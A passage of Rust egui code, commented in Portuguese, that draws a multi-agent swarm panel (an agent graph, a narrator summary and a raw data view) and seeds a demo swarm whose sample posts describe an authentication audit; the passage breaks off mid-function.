        let upto = if st.replay.is_some() { points.get(cur).copied().unwrap_or(0) } else { u64::MAX };
        if st.graph.as_ref().is_none_or(|(s, h, u, _)| *s != id || *h != head || *u != upto) {
            st.graph = Some((id.clone(), head, upto, Rc::new(view::graph(&e.entries, &e.roster, upto))));
        }
        let Some(g) = st.graph.as_ref().map(|x| x.3.clone()) else { return };
        let (hide_idle, draw_all) = (st.hide_idle, st.draw_all);
        let author = st.replay.as_ref().and_then(|_| points.get(cur)).and_then(|n| e.entries.binary_search_by_key(n, |x| x.n).ok()).map(|i| e.entries[i].from.clone());
        let caption = match (&st.replay, g.posts) {
            (_, 0) => "Nenhum post ainda".to_string(),
            (Some(_), _) => format!("Post {} de {len} (#{}), {} de conversa", cur + 1, points.get(cur).copied().unwrap_or(0), view::span_text(g.span_ms)),
            (None, n) => format!("{} em {}", plural(n, "post", "posts"), view::span_text(g.span_ms)),
        };
        ui.add_space(theme::SPACE_XXS);
        ui.horizontal(|ui| {
            ui.label(tabular(ui, &caption, theme::FS_SMALL, p.text3));
            // Ao vivo, mostra quem está trabalhando agora ao lado da legenda de posts.
            if live
                && let Some(m) = e.roster.active().find(|m| states.get(&m.spec.name) == Some(&State::Working))
            {
                let info = self.swarm_live_info(m.spec.session_id);
                let act = info.headline.as_deref().unwrap_or("trabalhando");
                let label = match &info.elapsed {
                    Some(el) => format!("· @{} ({act}, {el})", m.spec.name),
                    None => format!("· @{} ({act})", m.spec.name),
                };
                let resp = ui.add(egui::Label::new(RichText::new(label).size(theme::FS_SMALL).color(p.text2)).sense(Sense::click()).truncate());
                if resp.on_hover_cursor(egui::CursorIcon::PointingHand).on_hover_text(format!("Abrir a conversa de @{}", m.spec.name)).clicked() {
                    acts.push(Act::Open(m.spec.session_id));
                }
            }
        });
        ui.add_space(theme::SPACE_XS);

        const LEGEND_H: f32 = 26.0;
        let avail = ui.available_size();
        let (rect, area) = ui.allocate_exact_size(Vec2::new(avail.x, (avail.y - LEGEND_H).max(180.0)), Sense::click());
        let painter = ui.painter_at(rect);
        // A seta sob o ponteiro (fora das pastilhas, que respondem primeiro): clique filtra o Quadro.
        let pointer = area.hover_pos();
        let mut near: Option<(f32, usize)> = None;
        painter.rect(rect, CornerRadius::same(theme::ROW_RADIUS), p.surface, Stroke::new(1.0, p.border), egui::StrokeKind::Inside);
        let font = FontId::proportional(theme::FS_SMALL);
        // Quem não postou nem foi chamado some com "esconder quem não participou" (o coordenador fica).
        let touched = |name: &str| g.edges.iter().any(|x| (x.from == name || x.to == name) && (draw_all || !x.broadcast));
        let shown: Vec<&view::Node> = g.nodes.iter().filter(|n| !hide_idle || n.name == COORDINATOR || n.posts > 0 || touched(&n.name)).collect();
        let half = Vec2::new((rect.width() / 2.0 - 78.0).max(30.0), (rect.height() / 2.0 - 30.0).max(30.0));
        // Posição relativa ao centro, deslizando quando alguém entra ou sai (redimensionar não anima).
        let slide = |n: &view::Node| {
            let ease = |axis: &str, v: f32| ease_to(ui.ctx(), Id::unique(("swarm-node", &id, &n.name, axis)), v, theme::MOTION_PAGE);
            Vec2::new(ease("x", n.pos.0) * half.x, ease("y", n.pos.1) * half.y)
        };
        let pills: Vec<(egui::Rect, std::sync::Arc<egui::Galley>)> = shown
            .iter()
            .map(|n| {
                let galley = painter.layout_no_wrap(format!("@{}", n.name), font.clone(), Color32::PLACEHOLDER);
                let c = rect.center() + slide(n);
                (egui::Rect::from_center_size(c, Vec2::new(galley.size().x + 36.0, 28.0)), galley)
            })
            .collect();
        let pill_of = |name: &str| shown.iter().position(|n| n.name == name).map(|i| pills[i].0);
        // Uma chamada nova (ao vivo, ou o passo do replay) corre do autor até cada chamado.
        let now_s = ui.input(|i| i.time);
        let current = if self.swarm_ui.replay.is_some() { points.get(cur).copied() } else { points.last().copied() };
        if let Some(n) = current
            && self.swarm_ui.edge_pulse.is_none_or(|(m, _)| m != n)
        {
            // O primeiro desenho não dispara: só o que muda com a aba na tela.
            let at = if self.swarm_ui.edge_pulse.is_some() && motion(ui.ctx(), 1.0) > 0.0 { now_s } else { f64::NEG_INFINITY };
            self.swarm_ui.edge_pulse = Some((n, at));
        }
        let pulse = self
            .swarm_ui
            .edge_pulse
            .filter(|(_, at)| now_s - at < EDGE_PULSE_S)
            .and_then(|(n, at)| e.entries.binary_search_by_key(&n, |x| x.n).ok().map(|i| (&e.entries[i], ((now_s - at) / EDGE_PULSE_S) as f32)));
        if pulse.is_some() {
            ui.ctx().request_repaint();
        }
        // A seta realçada é a que estava sob o ponteiro no quadro anterior (o realce não pisca).
        let hovered_edge: Option<usize> = ui.data(|d| d.get_temp(area.id.with("edge")));
        for (k, edge) in g.edges.iter().enumerate() {
            if edge.broadcast && !draw_all {
                continue;
            }
            let (Some(ra), Some(rb)) = (pill_of(&edge.from), pill_of(&edge.to)) else { continue };
            let (a, b) = (ra.center(), rb.center());
            let d = b - a;
            let dist = d.length();
            if dist < 1.0 {
                continue;
            }
            // Curva para um lado fixo do sentido: ida e volta não ficam uma em cima da outra.
            let normal = Vec2::new(-d.y, d.x) / dist;
            let ctrl = a + d * 0.5 + normal * (dist * 0.18).min(54.0);
            let pts: Vec<egui::Pos2> = (0..=32)
                .map(|k| {
                    let t = k as f32 / 32.0;
                    let u = 1.0 - t;
                    (a.to_vec2() * (u * u) + ctrl.to_vec2() * (2.0 * u * t) + b.to_vec2() * (t * t)).to_pos2()
                })
                .filter(|q| !ra.expand(2.0).contains(*q) && !rb.expand(5.0).contains(*q))
                .collect();
            if pts.len() < 2 {
                continue;
            }
            if let Some(q) = pointer {
                let d = pts.windows(2).map(|w| dist_to_segment(q, w[0], w[1])).fold(f32::INFINITY, f32::min);
                if d < 6.0 && near.is_none_or(|(best, _)| d < best) {
                    near = Some((d, k));
                }
            }
            let hot = hovered_edge == Some(k);
            let color = if hot { p.accent } else if edge.broadcast { p.text3 } else { p.text2 };
            let stroke = Stroke::new(1.0 + (edge.count.min(9) as f32 - 1.0) * 0.32 + if hot { 0.8 } else { 0.0 }, color);
            if edge.broadcast {
                painter.extend(egui::Shape::dashed_line(&pts, stroke, 5.0, 4.0));
            } else {
                painter.add(egui::Shape::line(pts.clone(), stroke));
            }
            let tip = pts[pts.len() - 1];
            let dir = (tip - pts[pts.len() - 2]).normalized();
            let side = Vec2::new(-dir.y, dir.x);
            painter.add(egui::Shape::convex_polygon(vec![tip + dir * 2.0, tip - dir * 7.0 + side * 3.8, tip - dir * 7.0 - side * 3.8], color, Stroke::NONE));
            if let Some((post, t)) = pulse
                && post.from == edge.from
                && post.mentions.iter().any(|m| m.to == edge.to)
            {
                let at = pts[((pts.len() - 1) as f32 * egui::emath::easing::cubic_in_out(t)) as usize];
                painter.circle_filled(at, 3.5, p.accent.gamma_multiply(1.0 - 0.4 * t));
            }
            if edge.count > 1 {
                let mid = pts[pts.len() / 2];
                painter.circle_filled(mid, 8.5, p.surface);
                painter.text(mid, egui::Align2::CENTER_CENTER, edge.count.to_string(), FontId::proportional(theme::FS_CAPTION), p.text2);
            }
        }
        for (n, (r, galley)) in shown.iter().zip(&pills) {
            let state = if n.removed { State::Removed } else { states.get(&n.name).copied().unwrap_or(State::Waiting) };
            let speaking = author.as_ref() == Some(&n.name);
            let resp = ui.interact(*r, Id::unique(("swarm-node", &id, &n.name)), Sense::click());
            let tip = format!("@{}: {}, {}", n.name, plural(n.posts as usize, "post", "posts"), state_label(state).to_lowercase());
            resp.widget_info(|| egui::WidgetInfo::labeled(egui::Role::Button, true, &tip));
            let h = anim(ui, resp.id.with("hover"), resp.hovered());
            let radius = r.height() / 2.0;
            painter.rect_filled(*r, CornerRadius::same(radius as u8), p.raised.lerp_to_gamma(p.highlight, h));
            // A cor do agente, a mesma da placa dele no Quadro.
            if !n.removed {
                painter.rect_filled(*r, CornerRadius::same(radius as u8), theme::raised_fill(&p));
            }
            let line = if speaking { Stroke::new(1.6, p.accent) } else { Stroke::new(1.0, p.border_strong) };
            if n.plain_posts > 0 && !speaking {
                // Postou sem chamar ninguém: contorno pontilhado.
                let mut pts = rounded_rect_points(*r, radius);
                if let Some(first) = pts.first().copied() {
                    pts.push(first);
                }
                painter.extend(egui::Shape::dashed_line(&pts, line, 2.0, 3.0));
            } else {
                painter.rect_stroke(*r, CornerRadius::same(radius as u8), line, egui::StrokeKind::Inside);
            }
            // No replay a bolinha cheia é de quem fala naquele post; ao vivo, de quem trabalha.
            let dot = egui::pos2(r.left() + 14.0, r.center().y);
            if live {
                paint_state_dot(&painter, dot, 4.0, state, &p, Color32::TRANSPARENT);
                if state == State::Working {
                    paint_pulse(ui, &painter, dot, 4.0, state_color(state, &p));
                }
            } else if speaking {
                painter.circle_filled(dot, 4.0, p.accent);
            } else {
                painter.circle_stroke(dot, 3.4, Stroke::new(1.3, p.text3));
            }
            painter.galley(egui::pos2(r.left() + 25.0, r.center().y - galley.size().y / 2.0), galley.clone(), if n.removed { p.text3 } else { p.ink });
            focus_ring(ui, &resp, *r, radius as u8, &p);
            let member_sid = e.roster.get(&n.name).map(|m| m.spec.session_id).filter(|s| *s > 0 && self.store.session(*s).is_some());
            let tip = if member_sid.is_some() {
                format!("{tip}\nClique para filtrar o Quadro · Dois cliques para abrir a conversa")
            } else {
                format!("{tip}\nClique para ver os posts no Quadro")
            };
            let resp = resp.on_hover_text(tip).on_hover_cursor(egui::CursorIcon::PointingHand);
            if resp.double_clicked() && let Some(msid) = member_sid {
                acts.push(Act::Open(msid));
            } else if resp.clicked() {
                acts.push(Act::Filter(n.name.clone()));
            }
        }
        let over_pill = pointer.is_some_and(|q| pills.iter().any(|(r, _)| r.contains(q)));
        let near = near.filter(|_| !over_pill).map(|(_, k)| k);
        ui.data_mut(|d| match near {
            Some(k) => {
                d.insert_temp(area.id.with("edge"), k);
            }
            None => d.remove::<usize>(area.id.with("edge")),
        });
        if near != hovered_edge {
            ui.ctx().request_repaint();
        }
        if let Some(edge) = near.and_then(|k| g.edges.get(k)) {
            ui.ctx().set_cursor_icon(egui::CursorIcon::PointingHand);
            let calls = plural(edge.count as usize, "chamada", "chamadas");
            let tip = format!("{calls} de @{} para @{}\nClique para ver as conversas entre os dois", edge.from, edge.to);
            let clicked = area.clicked();
            area.on_hover_text_at_pointer(tip);
            if clicked {
                acts.push(Act::FilterPair(edge.from.clone(), edge.to.clone()));
            }
        }
        // Legenda.
        let (lr, _) = ui.allocate_exact_size(Vec2::new(avail.x, LEGEND_H), Sense::hover());
        let painter = ui.painter_at(lr);
        let font = FontId::proportional(theme::FS_CAPTION);
        let y = lr.center().y + 2.0;
        let mut x = lr.left() + 2.0;
        let word = |painter: &egui::Painter, x: &mut f32, text: &str| {
            let r = painter.text(egui::pos2(*x, y), egui::Align2::LEFT_CENTER, text, font.clone(), p.text3);
            *x = r.right() + 10.0;
        };
        painter.circle_filled(egui::pos2(x + 3.5, y), 3.4, p.ink);
        x += 10.0;
        word(&painter, &mut x, "ativo");
        painter.circle_filled(egui::pos2(x + 3.5, y), 3.4, p.warning);
        x += 10.0;
        word(&painter, &mut x, "pedindo você");
        painter.circle_stroke(egui::pos2(x + 3.5, y), 2.8, Stroke::new(1.3, p.text3));
        x += 10.0;
        word(&painter, &mut x, "esperando");
        painter.line_segment([egui::pos2(x, y), egui::pos2(x + 14.0, y)], Stroke::new(1.6, p.text2));
        x += 18.0;
        word(&painter, &mut x, "chamada");
        painter.extend(egui::Shape::dashed_line(&[egui::pos2(x, y), egui::pos2(x + 14.0, y)], Stroke::new(1.3, p.text3), 4.0, 3.0));
        x += 18.0;
        word(&painter, &mut x, "@all");
        painter.extend(egui::Shape::dashed_line(&[egui::pos2(x, y), egui::pos2(x + 14.0, y)], Stroke::new(1.3, p.border_strong), 2.0, 3.0));
        x += 18.0;
        word(&painter, &mut x, "sem chamar");
    }

    // ---------- Resumo ----------

    /// O resumo do narrador: o post mais novo no formato vira `view.json` (validado), e a aba
    /// desenha o que o arquivo diz. Refeito só quando um narrador posta (não a cada linha do
    /// quadro: isto lê e escreve arquivo).
    fn swarm_summary_refresh(&mut self, e: &Engine) {
        let head = e.roster.members.iter().filter(|m| m.spec.role == Role::Narrator).map(|m| m.last_post_n).max().unwrap_or(0);
        if self.swarm_ui.summary.as_ref().is_some_and(|(s, h, _)| s == e.id() && *h == head) {
            return;
        }
        let file = e.dir.join("view.json");
        let read = |file: &Path| match std::fs::metadata(file).map(|m| m.len()) {
            // Um arquivo enorme não é nem lido.
            Ok(len) if len > view::VIEW_MAX as u64 => Err(format!("o resumo tem {len} bytes, acima do limite de {}", view::VIEW_MAX)),
            Ok(_) => std::fs::read(file).map_err(|err| format!("não consegui ler o resumo: {err}")).and_then(|bytes| view::validate_view(&bytes).map(Some)),
            Err(err) if err.kind() == std::io::ErrorKind::NotFound => Ok(None),
            Err(err) => Err(format!("não consegui ler o resumo: {err}")),
        };
        let mut on_disk = read(&file);
        if let Some(v) = view::latest_view(&e.entries, &e.roster)
            && on_disk.as_ref().ok().and_then(|x| x.as_ref()) != Some(&v)
        {
            on_disk = view::save_view(&e.dir, &v).map(|()| Some(v));
        }
        self.swarm_ui.summary = Some((e.id().to_string(), head, on_disk));
    }

    fn swarm_summary(&mut self, ui: &mut Ui, e: &Engine, acts: &mut Vec<Act>) {
        let p = self.palette;
        self.swarm_summary_refresh(e);
        let narrator = e.roster.active().any(|m| m.spec.role == Role::Narrator);
        let v = match self.swarm_ui.summary.as_ref().map(|x| &x.2) {
            Some(Ok(Some(v))) => v.clone(),
            Some(Err(why)) => {
                ui.add(egui::Label::new(RichText::new(format!("O resumo gravado não pôde ser mostrado: {why}.")).size(theme::FS_SMALL).color(p.danger)).wrap());
                return;
            }
            _ => {
                let text = if narrator { "O narrador ainda não postou um resumo." } else { "Sem narrador neste swarm. Peça um ao coordenador para ver o resumo aqui." };
                if empty_state(ui, &p, "📄", text, (!narrator).then_some("Abrir a conversa do coordenador")) {
                    acts.extend(e.roster.get(COORDINATOR).map(|m| Act::Open(m.spec.session_id)));
                }
                return;
            }
        };
        // A citação de um item: `#12` leva ao post, `@nome` filtra o Quadro por esse agente.
        let cite = |ui: &mut Ui, c: &str, acts: &mut Vec<Act>| {
            let c = c.trim();
            let tip = if c.starts_with('#') { "Ir a este post no Quadro" } else { "Ver os posts deste agente no Quadro" };
            if text_link(ui, c, theme::FS_SMALL, &p).on_hover_cursor(egui::CursorIcon::PointingHand).on_hover_text(tip).clicked() {
                match (c.strip_prefix('#').and_then(|n| n.parse().ok()), c.strip_prefix('@')) {
                    (Some(n), _) => acts.push(Act::Jump(n)),
                    (None, Some(name)) => acts.push(Act::Filter(name.to_string())),
                    _ => {}
                }
            }
        };
        let item = |ui: &mut Ui, lead: &dyn Fn(&mut Ui), text: &str, c: &str, acts: &mut Vec<Act>| {
            ui.horizontal_top(|ui| {
                lead(ui);
                ui.with_layout(Layout::right_to_left(Align::Min), |ui| {
                    cite(ui, c, acts);
                    ui.with_layout(Layout::left_to_right(Align::Min), |ui| {
                        ui.add(egui::Label::new(RichText::new(text).size(theme::FS_UI).color(p.ink)).wrap());
                    });
                });
            });
            ui.add_space(theme::SPACE_XS);
        };
        let out = egui::ScrollArea::vertical().id_salt(("swarm-summary", e.id())).auto_shrink([false, false]).show(ui, |ui| {
            ui.set_width(ui.available_width() - SCROLL_GUTTER);
            if !v.goal.is_empty() {
                ui.label(RichText::new("Objetivo").size(theme::FS_CAPTION).color(p.text3));
                ui.add(egui::Label::new(RichText::new(&v.goal).font(theme::medium(theme::FS_READ)).color(p.ink)).wrap());
                ui.add_space(theme::SPACE_M);
            }
            if !v.phase.is_empty() {
                ui.label(RichText::new("Fase").size(theme::FS_CAPTION).color(p.text3));
                ui.add(egui::Label::new(RichText::new(&v.phase).size(theme::FS_UI).color(p.text2)).wrap());
                ui.add_space(theme::SPACE_M);
            }
            if !v.fronts.is_empty() {
                group_label(ui, &p, "Frentes de trabalho", v.fronts.len(), None);
                for f in &v.fronts {
                    let (ink, fill) = match f.state {
                        // Etiquetas neutras; o tom diz o andamento e só o bloqueio leva cor.
                        FrontState::Active => (p.ink, p.border),
                        FrontState::Done => (p.text3, p.border),
                        FrontState::Blocked | FrontState::Failed => (p.danger, p.border),
                        FrontState::Review => (p.text2, p.border),
                        FrontState::Queued => (p.text3, p.hover),
                    };
                    let lead = |ui: &mut Ui| {
                        let label = f.state.label();
                        // Todas as etiquetas com a largura da maior: os títulos começam alinhados.
                        let w = tag_width(ui.painter(), FrontState::Review.label());
                        let (r, _) = ui.allocate_exact_size(Vec2::new(w, 20.0), Sense::hover());
                        paint_tag(ui.painter(), r.left_center(), label, ink, fill);
                    };
                    item(ui, &lead, &f.title, &f.cite, acts);
                }
                ui.add_space(theme::SPACE_S);
            }
            for (title, list, glyph, color) in [("Precisa de atenção", &v.attention, "alert", p.warning), ("Riscos", &v.risks, "ⓘ", p.text3)] {
                if list.is_empty() {
                    continue;
                }
                group_label(ui, &p, title, list.len(), None);
                for i in list {
                    let lead = |ui: &mut Ui| {
                        let (r, _) = ui.allocate_exact_size(Vec2::new(18.0, 20.0), Sense::hover());
                        paint_icon(ui.painter(), r.center(), glyph, 14.0, color);
                    };
                    item(ui, &lead, &i.text, &i.cite, acts);
                }
                ui.add_space(theme::SPACE_S);
            }
            if v.from_n > 0 {
                ui.add_space(theme::SPACE_XS);
                ui.horizontal(|ui| {
                    ui.label(RichText::new("Do resumo do narrador,").size(theme::FS_CAPTION).color(p.text3));
                    cite(ui, &format!("#{}", v.from_n), acts);
                });
            }
        });
        scroll_fades(ui, &out, p.sidebar);
    }

    // ---------- Dados ----------

    fn swarm_data(&mut self, ui: &mut Ui, e: &Engine) {
        let p = self.palette;
        let roster = self.swarm_ui.data_roster;
        let lines: Rc<[String]> = if roster {
            let sig = e
                .roster
                .members
                .iter()
                .map(|m| {
                    m.last_post_n
                        .wrapping_add(u64::from(m.posts))
                        .wrapping_add(u64::from(m.removed))
                        .wrapping_add(u64::from(m.paused))
                })
                .fold(e.title().len() as u64, u64::wrapping_add);
            let key = (e.id().to_string(), e.roster.members.len(), e.entries.len(), e.meta.stopped, sig);
            if let Some((cached_key, cached)) = &self.swarm_ui.data_roster_lines
                && cached_key == &key
            {
                Rc::clone(cached)
            } else {
                let members: Vec<serde_json::Value> = e
                    .roster
                    .members
                    .iter()
                    .map(|m| {
                        serde_json::json!({
                            "name": m.spec.name, "role": m.spec.role.word(), "role_line": m.spec.role_line, "session": m.spec.session_id, "model": m.spec.model,
                            "created_by": m.spec.created_by, "workspace": format!("{:?}", m.spec.workspace).to_lowercase(), "with": m.spec.with, "readonly": m.spec.readonly,
                            "added_at": m.added_n, "brief": m.brief_n, "posts": m.posts, "last_post": m.last_post_n, "removed": m.removed, "paused": m.paused,
                        })
                    })
                    .collect();
                let all = serde_json::json!({"swarm": e.id(), "title": e.title(), "head": e.roster.head, "stopped": e.meta.stopped, "budget_tokens": e.meta.budget_tokens, "members": members});
                let built: Rc<[String]> = serde_json::to_string_pretty(&all)
                    .unwrap_or_default()
                    .lines()
                    .map(str::to_string)
                    .collect();
                self.swarm_ui.data_roster_lines = Some((key, Rc::clone(&built)));
                built
            }
        } else {
            Rc::from([])
        };
        let total = if roster { lines.len() } else { e.entries.len() };
        ui.horizontal(|ui| {
            let items: [(&str, Option<(&str, Color32)>); 2] = [("Quadro", None), ("Registro", None)];
            if let Some(k) = segmented(ui, &p, Id::unique("swarm-data"), 200.0, &items, roster as usize) {
                self.swarm_ui.data_roster = k == 1;
            }
            ui.label(RichText::new(plural(total, "linha", "linhas")).size(theme::FS_SMALL).color(p.text3));
            ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                if Btn::new("Copiar tudo", Kind::Secondary).small().icon("⧉", p.text2).show(ui, &p).clicked() {
                    // Só na hora do clique: o quadro inteiro pode ter muitos MB.
                    let text = if roster { lines.join("\n") } else { e.entries.iter().filter_map(|x| serde_json::to_string(x).ok()).collect::<Vec<_>>().join("\n") };
                    ui.ctx().copy_text(text);
                    self.toast_with(if roster { "Registro copiado." } else { "Quadro copiado." }, ToastIcon::Ok, None);
                }
            });
        });
        ui.add_space(theme::SPACE_M);
        let mut copied = false;
        egui::Frame::new().fill(p.code_bg).stroke(Stroke::new(1.0, p.border)).corner_radius(CornerRadius::same(theme::BLOCK_RADIUS)).inner_margin(theme::CARD_PAD).show(ui, |ui| {
            let out = egui::ScrollArea::vertical().id_salt(("swarm-data", e.id(), roster)).auto_shrink([false, false]).stick_to_bottom(!roster).show_rows(ui, CODE_ROW_H, total, |ui, range| {
                ui.set_width(ui.available_width() - SCROLL_GUTTER);
                for i in range {
                    let line = if roster { lines[i].clone() } else { serde_json::to_string(&e.entries[i]).unwrap_or_default() };
                    let (r, resp) = ui.allocate_exact_size(Vec2::new(ui.available_width(), CODE_ROW_H), Sense::click());
                    resp.widget_info(|| egui::WidgetInfo::labeled(egui::Role::Button, true, format!("Copiar a linha {}", i + 1)));
                    focus_ring(ui, &resp, r, theme::RADIUS_XS, &p);
                    let h = anim(ui, resp.id.with("hover"), resp.hovered());
                    if h > 0.0 {
                        ui.painter().rect_filled(r, CornerRadius::same(theme::RADIUS_XS), p.hover.gamma_multiply(h));
                    }
                    paint_elided(ui.painter(), egui::pos2(r.left() + 4.0, r.center().y), &line, FontId::monospace(theme::MONO_SMALL), p.text2.lerp_to_gamma(p.ink, h), r.width() - 8.0);
                    let tip = if !roster {
                        serde_json::to_string_pretty(&e.entries[i]).map(|pretty| format!("{pretty}\n\nClique para copiar esta linha")).unwrap_or_else(|_| "Clique para copiar esta linha".into())
                    } else {
                        "Clique para copiar esta linha".into()
                    };
                    if resp.on_hover_text(tip).clicked() {
                        ui.ctx().copy_text(line);
                        copied = true;
                    }
                }
            });
            scroll_fades(ui, &out, p.code_bg);
        });
        if copied {
            self.toast_with("Linha copiada.", ToastIcon::Ok, None);
        }
    }

    // ---------- fora do painel: tela principal (discreto, estilo Antigravity) ----------

    /// Barra limpa e sem caixa no topo da conversa de um agente (fora do coordenador): volta em
    /// 1 clique ao `@coordinator` e mostra o papel/estado sem poluir a tela.
    pub(super) fn swarm_agent_banner(&mut self, ui: &mut Ui, sid: u64) {
        let Some(l) = self.store.session(sid).and_then(|s| s.swarm.clone()).filter(|l| l.member != COORDINATOR) else { return };
        let Some(e) = self.swarms.get(&l.id) else { return };
        let p = self.palette;
        let coord_sid = e.roster.get(COORDINATOR).map(|m| m.spec.session_id);
        let state = e.state(&l.member, self);
        let member = e.roster.get(&l.member);
        let role = member.map_or(role_label(l.role), |m| role_label(m.spec.role));
        let owns = member.is_some_and(|m| m.spec.workspace != Workspace::Same && !m.removed);
        let live_info = self.swarm_live_info(sid);
        let mut go_coord = false;
        let row_out = ui.horizontal(|ui| {
            if coord_sid.is_some()
                && text_link(ui, "← Voltar ao coordenador", theme::FS_SMALL, &p).on_hover_text("Voltar para a conversa principal do @coordinator").clicked()
            {
                go_coord = true;
            }
            ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                let status_text = match (state, &live_info.elapsed) {
                    (State::Working, Some(el)) => format!("{} · {el}", state_label(state)),
                    _ => state_label(state).to_string(),
                };
                ui.label(tabular(ui, &status_text, theme::FS_CAPTION, state_color(state, &p)));
                let (dr, _) = ui.allocate_exact_size(Vec2::splat(10.0), Sense::hover());
                paint_state_dot(ui.painter(), dr.center(), 3.0, state, &p, Color32::TRANSPARENT);
                if state == State::Working {
                    paint_pulse(ui, ui.painter(), dr.center(), 3.0, state_color(state, &p));
                }
                let kind_text = if owns { format!("{role} · pasta própria") } else { role.to_string() };
                ui.label(RichText::new(kind_text).size(theme::FS_CAPTION).color(p.text3));
            });
        });
        let y = row_out.response.rect.bottom() + 6.0;
        ui.painter().hline(row_out.response.rect.x_range(), y, Stroke::new(1.0, p.border));
        ui.add_space(theme::SPACE_L);
        if go_coord && let Some(csid) = coord_sid {
            self.select_session(csid);
        }
    }

    /// Indicador silencioso sob a conversa do coordenador quando o painel à direita está fechado:
    /// mantém a conversa principal limpa (todo o acompanhamento rico fica no painel direito).
    pub(super) fn swarm_footer(&mut self, ui: &mut Ui, sid: u64) {
        // Com o painel aberto à direita, nada se repete no meio da conversa principal.
        if self.swarm_panel_shown() {
            return;
        }
        let Some(l) = self.store.session(sid).and_then(|s| s.swarm.clone()).filter(|l| l.member == COORDINATOR) else { return };
        let Some(e) = self.swarms.get(&l.id) else { return };
        let p = self.palette;
        let working: Vec<String> = e
            .roster
            .active()
            .filter(|m| m.spec.name != COORDINATOR && e.state(&m.spec.name, self) == State::Working)
            .map(|m| m.spec.name.clone())
            .collect();
        let pending = self.swarm_pending(e);
        if working.is_empty() && pending.is_empty() {
            return;
        }
        let mut parts = Vec::new();
        if working.len() == 1 {
            parts.push(format!("@{} trabalhando", working[0]));
        } else if !working.is_empty() {
            parts.push(format!("{} agentes trabalhando", working.len()));
        }
        if !pending.is_empty() {
            parts.push(format!("{} aguardando você", plural(pending.len(), "pedido", "pedidos")));
        }
        let summary = parts.join(" · ");
        let mut open_panel = false;
        ui.add_space(theme::SPACE_M);
        ui.horizontal(|ui| {
            let (dr, _) = ui.allocate_exact_size(Vec2::splat(12.0), Sense::hover());
            let color = if !pending.is_empty() { p.warning } else { p.ink };
            ui.painter().circle_filled(dr.center(), 3.0, color);
            paint_pulse(ui, ui.painter(), dr.center(), 3.0, color);
            ui.label(RichText::new(&summary).size(theme::FS_SMALL).color(if !pending.is_empty() { p.warning } else { p.text2 }));
            ui.add_space(theme::SPACE_S);
            if text_link(ui, "Abrir painel", theme::FS_SMALL, &p).clicked() {
                open_panel = true;
            }
        });
        if open_panel {
            self.swarm_ui.open = true;
        }
    }

    /// Só para as fotos de conferência e os testes: um swarm de exemplo (em `root`, fora dos
    /// dados do app) na sessão aberta, com o painel na aba pedida.
    pub fn demo_swarm(&mut self, root: PathBuf, tab: &str) -> Option<String> {
        use crate::swarm::board::Board;
        use crate::swarm::mentions;
        use crate::swarm::roster::{Control, MemberSpec, Roster};
        let sid = self.store.selected_session?;
        let pid = self.store.session(sid)?.project_id;
        let agent = self.store.project(pid)?.agent;
        let _ = std::fs::remove_dir_all(&root);
        self.swarm_root = root.clone();
        let engine = Engine::create(&root, pid, sid, agent, "opus").ok()?;
        let (id, dir) = (engine.id().to_string(), engine.dir.clone());
        self.store.session_mut(sid)?.swarm = Some(store::SwarmLink { id: id.clone(), member: COORDINATOR.into(), role: Role::Coordinator });
        let board = Board::at(&dir);
        let mut roster = engine.roster.clone();
        let t0 = store::now_ms().saturating_sub(42 * 60_000);
        let mut clock = 0u64;
        let mut put = |roster: &mut Roster, mut e: Line, minutes: u64| -> u64 {
            clock += minutes;
            e.at_ms = t0 + clock * 60_000;
            // Como o servidor do quadro: as menções são resolvidas na hora, e o narrador não chama ninguém.
            if e.kind == LineKind::Post && !roster.get(&e.from).is_some_and(|m| m.spec.role == Role::Narrator) {
                e.mentions = mentions::resolve(&e.text, &e.from, roster).map(|r| r.mentions).unwrap_or_default();
            }
            match board.append(e) {
                Ok(e) => {
                    roster.apply(&e);
                    e.n
                }
                Err(_) => 0,
            }
        };
        fn say(put: &mut impl FnMut(&mut Roster, Line, u64) -> u64, roster: &mut Roster, from: &str, text: &str, minutes: u64) -> u64 {
            put(roster, Line::post(from, text, Vec::new()), minutes)
        }
        let mut sessions = HashMap::new();
        for (name, role, line, model, workspace) in [
            ("backend", Role::Worker, "Auditoria do login e dos tokens", "sonnet", Workspace::Same),
            ("writer", Role::Worker, "Corrige o que a auditoria achar, na cópia dele", "sonnet", Workspace::Copy),
            ("check", Role::Verifier, "Roda os testes e confere cada correção", "haiku", Workspace::Same),
            ("scribe", Role::Narrator, "Mantém o resumo do trabalho", "haiku", Workspace::Same),
            ("docs", Role::Worker, "Atualiza o README", "haiku", Workspace::Same),
        ] {
            let s = self.store.add_session(pid);
            let x = self.store.session_mut(s)?;
            x.title = format!("@{name}");
            x.swarm = Some(store::SwarmLink { id: id.clone(), member: name.into(), role });
            x.model_override = Some(model.into());
            sessions.insert(name, s);
            let member = MemberSpec { name: name.into(), role, role_line: line.into(), session_id: s, agent, model: model.into(), created_by: COORDINATOR.into(), workspace, readonly: role == Role::Verifier, with: String::new(), channels: Vec::new() };
            put(&mut roster, Line::control(crate::swarm::roster::APP, Control::Add { member }), 0);
        }
        put(&mut roster, Line::control(crate::swarm::roster::APP, Control::Title { title: "Auditoria do login".into() }), 0);
        say(&mut put, &mut roster, COORDINATOR, "@backend audit src/auth.rs: token expiry, session revocation and what gets logged. Touch nothing. Done = a list of issues with file:line.", 1);
        say(&mut put, &mut roster, COORDINATOR, "@docs wait for the fixes, then update the README section on sessions.", 0);
        let found = say(&mut put, &mut roster, "backend", "@coordinator three issues: tokens never expire (src/auth.rs:88), logout keeps the refresh token (src/auth.rs:131), and the password is logged on failure (src/auth.rs:57).", 6);
        say(&mut put, &mut roster, "backend", "The third one is the worst: it reaches the shared log file.", 1);
        say(&mut put, &mut roster, COORDINATOR, &format!("@writer fix the three issues from #{found} in your copy, one commit each. @check verify each fix when it lands."), 2);
        say(&mut put, &mut roster, "writer", "@check expiry and logout are fixed in my copy, tests added. Working on the log line now.", 9);
        let seen = say(&mut put, &mut roster, "check", "@writer expiry passes. Logout fails: `revoke_refresh` is called after the session is dropped, see #9.", 4);
        say(&mut put, &mut roster, COORDINATOR, "@all stop touching src/auth.rs until @writer says the logout fix is in.", 1);
        say(&mut put, &mut roster, "writer", "@check reordered the calls, please run it again.", 5);
        say(&mut put, &mut roster, "docs", "Noted, drafting the README text meanwhile.", 1);
        put(&mut roster, Line::note("member docs looks stuck: it has been working for 10 minutes without any output.", Vec::new()), 3);
        say(&mut put, &mut roster,
            "scribe",
